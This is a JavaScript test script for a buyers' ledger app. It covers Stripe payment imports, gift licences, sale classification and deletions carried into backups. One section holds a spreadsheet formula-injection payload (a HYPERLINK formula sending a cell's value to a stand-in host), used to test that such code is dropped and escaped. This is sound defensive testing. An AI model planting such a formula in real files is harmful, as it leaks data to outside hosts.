// Vdex Buyers, review fixes in the book and its imports (buyers/app/book.js, buyers/app/import.js):
//   - a Stripe payments export whose id column holds PaymentIntents (pi_…) is read, not dropped;
//   - a gift stays a gift through the ledger (exported as type "gift", read back so, and a ledger row never changes
//     what kind of record an existing one is);
//   - a ledger code that does not check out against the keys is left out (never kept as free text that a spreadsheet
//     could run), and the ledger export guards its code column too;
//   - a Stripe payment is a desktop licence only when it came through a Vdex payment link (known after Match with the
//     shop), a team payment only with a subscription or a price named as a team one, and otherwise "Other Stripe sale"
//     with no made-up ref; an import that cannot tell never undoes what Match with the shop said;
//   - a deletion at a person's request is carried into a backup being restored, and into the backups themselves, so
//     restoring an older copy never brings the person back.
const path = require('path');
const ok = (name, cond, extra = '') => console.log((cond ? 'PASS ' : 'FAIL ') + name + (extra ? ' — ' + extra : ''));
const ROOT = process.env.VDEX_ROOT || path.resolve(__dirname, '../..');

(async () => {
  try {
    const Book = require(path.join(ROOT, 'buyers/app/book.js'));
    const Import = require(path.join(ROOT, 'buyers/app/import.js'));
    const codes = require(path.join(ROOT, 'desktop/licence-codes.js'));

    /* ------------------------ PaymentIntent ids ------------------------ */
    const pi = await Import.parse('id,Created date (UTC),Amount,Amount Refunded,Currency,Captured,Status,Customer Email,Fee\npi_3Abc123,2026-11-02 10:00:00,19.00,0.00,gbp,true,Paid,a@example.com,0.50\n');
    ok('a payments export listing PaymentIntents (pi_… in its id column) is read, not dropped', pi.kind === 'stripe-payments' && pi.rows.length === 1 && pi.rows[0].ids.pi === 'pi_3Abc123' && !pi.rows[0].ids.charge && pi.rows[0].amount === 1900, JSON.stringify(pi.report.skipped));
    const bk = Book.emptyBook();
    await Book.merge(bk, pi.rows);
    ok('…and imported twice it is still one record (matched by its payment)', (await Book.merge(bk, pi.rows)).added === 0 && bk.records.length === 1);

    /* ------------------------------ gifts ------------------------------ */
    const owner = await codes.newKeyPair(), KEYS = { 1: owner.publicKey }, priv = await codes.importPrivate(codes.b64u.enc(owner.pkcs8));
    const verify = c => codes.verifyCode(c, { keys: KEYS });
    const giftCode = await codes.signCode(priv, 1, { name: 'Ann', email: 'ann@example.com', comp: true, issued: '2026-12-01' });
    const giftRef = (await verify(giftCode)).licence.ref;
    const b = Book.emptyBook();
    const gift = Book.addRecord(b, { kind: 'code', source: 'gift', label: 'Gift licence', name: 'Ann', email: 'ann@example.com', date: '2026-12-01', seats: 3, comp: true, code: giftCode, ref: giftRef }, 'Made here');
    const led = Book.exportLedger(b);
    ok('the ledger export says a gift is a gift', led.split('\r\n')[1].split(',')[2] === 'gift', led);
    const back = await Import.parse(led, { verify });
    ok('…and reading it back gives a gift', back.rows[0].source === 'gift' && back.rows[0].label === 'Gift licence', JSON.stringify(back.rows[0]));
    const m = await Book.merge(b, back.rows, { file: 'ledger.csv' });
    ok('re-importing the ledger leaves the gift a gift (nothing changed)', gift.source === 'gift' && gift.label === 'Gift licence' && m.updated === 0, JSON.stringify(m.changes));
    const oldStyle = led.replace(',gift,', ',free,');
    await Book.merge(b, (await Import.parse(oldStyle, { verify })).rows, { file: 'old ledger.csv' });
    ok('…even from the generator\'s own ledger, which only knows free and paid', gift.source === 'gift' && gift.label === 'Gift licence');

    /* --------------------- unverified ledger codes --------------------- */
    const evil = '=HYPERLINK("https://x.example/?"&B2,"open")';
    const hostile = `issued,ref,type,name,email,expires,seats,note,code\r\n2026-10-01,1:77,free,Eve,eve@example.com,,3,,'${evil}\r\n`;
    const h = await Import.parse(hostile, { verify });
    ok('a ledger code that does not check out is left out, with a warning (the rest of the line is kept)', h.rows.length === 1 && !h.rows[0].code && h.rows[0].ref === '1:77' && h.report.warnings.length === 1 && /left out/.test(h.report.warnings[0].why), JSON.stringify(h.rows[0]));
    const noVerifier = await Import.parse(hostile);
    ok('…also when there is nothing to check it with', !noVerifier.rows[0].code);
    const hb = Book.emptyBook();
    Book.addRecord(hb, { kind: 'code', source: 'free', ref: '1:78', code: evil, comp: true }, 'test');
    const hl = Book.exportLedger(hb);
    ok('the ledger export guards its code column against formulas too', hl.includes(`"'=HYPERLINK(`) && !/,=HYPERLINK/.test(hl), hl);

    /* -------------------------- what a sale is -------------------------- */
    const head = 'id,Description,Created date (UTC),Amount,Amount Refunded,Currency,Captured,Status,Customer Email,Customer Name,Invoice ID,PaymentIntent ID,Checkout Session ID,Payment Link,Price ID,Fee';
    const row = (id, desc, inv, cs, link, price = '') => `${id},${desc},2026-11-02 10:00:00,20.00,0.00,usd,true,Paid,${id}@example.com,N ${id},${inv},pi_${id.slice(3)},${cs},${link},${price},1.00`;
    const csv = [head,
      row('ch_vdexInv01', 'Payment for Invoice', 'in_1A', 'cs_test_vdexInvoiceSession0001', 'plink_vdex'),   // a Vdex sale with an invoice
      row('ch_other0001', 'Mug', '', 'cs_test_otherShopSession00001', 'plink_mug'),                             // another product
      row('ch_teamSub01', 'Subscription creation', 'in_1B', '', ''),                                            // a team subscription
      row('ch_teamNamed', 'Payment for Invoice', 'in_1C', '', '', 'price_team'),                               // an invoice for a named team price
      row('ch_plainInv1', 'Payment for Invoice', 'in_1D', '', ''),                                              // an invoice, nothing else known
    ].join('\n') + '\n';
    const labels = { price_team: 'Team licence' }, links = ['plink_vdex'];
    const c = await Import.parse(csv, { labels, links });
    const by = id => c.rows.find(r => r.ids.charge === id);
    ok('a payment through the Vdex payment link is a desktop licence, with its ref, even with an invoice', by('ch_vdexInv01').source === 'stripe' && by('ch_vdexInv01').label === 'Desktop licence' && by('ch_vdexInv01').ref === (await Book.refFromSession('cs_test_vdexInvoiceSession0001')), JSON.stringify(by('ch_vdexInv01')));
    ok('a payment through another payment link is "Other Stripe sale", with no ref', by('ch_other0001').source === 'other' && by('ch_other0001').label === 'Other Stripe sale' && !by('ch_other0001').ref);
    ok('a subscription\'s payment, or an invoice for a price named as a team one, is a team payment', by('ch_teamSub01').source === 'team' && by('ch_teamNamed').source === 'team' && by('ch_teamNamed').label === 'Team licence');
    ok('an invoice that is neither is not called a team payment: "Other Stripe sale"', by('ch_plainInv1').source === 'other' && !by('ch_plainInv1').ref, JSON.stringify(by('ch_plainInv1')));
    ok('"Other Stripe sale" is a source of its own', Book.SOURCES.other === 'Other Stripe sale');
    const unknown = await Import.parse(csv);
    ok('before the Vdex payment links are known, a checkout payment with no invoice is still taken as a desktop licence', (unknown.rows.find(r => r.ids.charge === 'ch_other0001')).source === 'stripe');

    // Match with the shop: the shop's orders are Vdex's, and their payment links are remembered.
    const sb = Book.emptyBook();
    await Book.merge(sb, c.rows);
    const plain = sb.records.find(r => r.ids.charge === 'ch_plainInv1');
    await Book.matchOrders(sb, [{ session: 'cs_test_plainInvoiceSessio001', created: '2026-11-02', name: 'N', email: 'ch_plainInv1@example.com', amount: 2000, currency: 'usd', pi: 'pi_plainInv1', link: 'plink_vdex', ref: '2:5', cancelled: null }]);
    ok('Match with the shop makes an order it finds a desktop licence, with its ref', plain.source === 'stripe' && plain.label === 'Desktop licence' && plain.ref === '2:5', JSON.stringify(plain));
    ok('…and remembers the Vdex payment links for the next import', JSON.stringify(sb.settings.links) === '["plink_vdex"]');
    await Book.merge(sb, (await Import.parse(csv, { labels })).rows);
    ok('an import that cannot tell never undoes it', plain.source === 'stripe' && plain.label === 'Desktop licence' && plain.ref === '2:5');

    /* ---------------- deletions carried into older copies ---------------- */
    const live = Book.emptyBook();
    Book.addRecord(live, { kind: 'payment', source: 'stripe', name: 'Dan', email: 'dan@example.com', ids: { charge: 'ch_dan' }, ref: '2:9' }, 'x');
    Book.addRecord(live, { kind: 'payment', source: 'stripe', name: 'Eve', email: 'eve@example.com', ids: { charge: 'ch_eve' } }, 'x');
    const old = JSON.parse(JSON.stringify(live)); // a backup from before the deletion
    await Book.forget(live, 'dan@example.com');
    const removed = await Book.applyForgotten(old, live);
    ok('a backup restored after a deletion loses the person again, and keeps the note that they were deleted', removed === 1 && old.records.length === 1 && old.records[0].email === 'eve@example.com' && old.forgotten.length === 1);
    ok('…so the next import does not bring them back either', (await Book.merge(old, [{ kind: 'payment', source: 'stripe', email: 'dan@example.com', ids: { charge: 'ch_dan2' } }])).added === 0);
    ok('…and applying it twice changes nothing more', (await Book.applyForgotten(old, live)) === 0 && old.forgotten.length === 1);
    const otherSalt = JSON.parse(JSON.stringify(live)); otherSalt.salt = 'b3RoZXJzYWx0b3RoZXJzYWx0';
    otherSalt.forgotten = [];
    otherSalt.records.push({ id: 'z', kind: 'payment', ids: { charge: 'ch_dan_new' }, email: 'dan@example.com', history: [], mails: [], edited: [] });
    ok('…even in a copy whose scrambling salt is not the same (the note keeps the salt its address was scrambled with)', (await Book.applyForgotten(otherSalt, live)) === 1 && !otherSalt.records.some(r => r.email === 'dan@example.com'));
  } catch (e) {
    console.log('FAIL spec crashed — ' + (e && e.stack || e));
    process.exitCode = 1;
  }
})();
